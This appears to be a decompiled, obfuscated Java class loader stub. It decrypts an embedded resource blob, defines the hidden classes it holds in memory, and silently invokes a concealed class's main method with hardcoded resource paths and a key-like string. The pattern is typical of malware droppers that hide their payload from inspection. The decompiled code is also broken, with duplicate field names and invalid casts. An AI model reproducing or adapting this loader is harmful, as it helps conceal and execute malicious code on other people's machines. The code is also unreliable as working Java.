package net.java;

import java.io.ByteArrayInputStream;
import java.io.DataInputStream;
import java.io.FilterInputStream;
import java.lang.reflect.Method;
import java.util.HashMap;
import net.java.l;

/*
 * Duplicate member names detected
 */
public class n
extends ClassLoader {
    public static String a = "/64FV7OQUIMC8I";
    private static String b = "/net/java/a";
    private static String c = "/net/java/b";
    private static String d = "/net/java/c";
    private static String e = "/net/java/d";
    private static String f = "/net/java/e";
    private static long a = -1083759330220665782L;
    private static long b = -4062297973245990737L;
    private static long c = -8461988079585481081L;
    private HashMap a = new HashMap();

    public n() {
        Object object = l.b(l.a());
        object = new DataInputStream(new ByteArrayInputStream((byte[])object));
        try {
            while (((FilterInputStream)object).available() > 0) {
                String string = ((DataInputStream)object).readUTF();
                byte[] byArray = new byte[((DataInputStream)object).readInt()];
                ((DataInputStream)object).readFully(byArray);
                this.a.put(string, byArray);
            }
            return;
        }
        catch (Exception exception) {
            exception.printStackTrace();
            return;
        }
    }

    public synchronized Class loadClass(String string) {
        Class<?> clazz = this.findLoadedClass(string);
        if (clazz == null) {
            byte[] byArray = (byte[])this.a.get(string);
            clazz = (Class<?>)byArray;
            if (byArray == null) {
                return super.loadClass(string);
            }
            return this.defineClass(string, (byte[])clazz, 0, ((Object)clazz).length);
        }
        return clazz;
    }

    public static void a() {
        l.a = d;
        l.b = c;
        l.c = b;
        l.a = a;
        l.b = b;
        l.c = c;
    }

    public static void main(String[] stringArray) {
        n.a();
        Object object = new n();
        try {
            object = ((ClassLoader)object).loadClass("a").getDeclaredMethod("main", String[].class);
            String[] stringArray2 = new String[stringArray.length + 6];
            String[] stringArray3 = stringArray2;
            stringArray2[0] = b;
            stringArray3[1] = c;
            stringArray3[2] = d;
            stringArray3[3] = e;
            stringArray3[4] = f;
            stringArray3[5] = a;
            System.arraycopy(stringArray, 0, stringArray3, 6, stringArray.length);
            ((Method)object).invoke(null, new Object[]{stringArray3});
            return;
        }
        catch (Throwable throwable) {
            return;
        }
    }
}
